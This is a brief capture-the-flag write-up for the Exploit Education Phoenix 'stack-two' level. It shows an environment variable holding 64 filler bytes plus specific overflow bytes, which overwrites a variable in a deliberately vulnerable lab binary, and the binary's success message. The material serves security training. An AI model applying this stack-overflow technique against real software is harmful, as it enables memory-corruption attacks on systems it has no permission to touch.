# stack-two

same overflow again but this time through an environment variable instead of argv or stdin

```bash
user@phoenix-amd64:/opt/phoenix/amd64$ export ExploitEducation=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA$'\x0a\x09\x0a\x0d'
user@phoenix-amd64:/opt/phoenix/amd64$ ./stack-two
Welcome to phoenix/stack-two, brought to you by https://exploit.education
Well done, you have successfully set changeme to the correct value
```
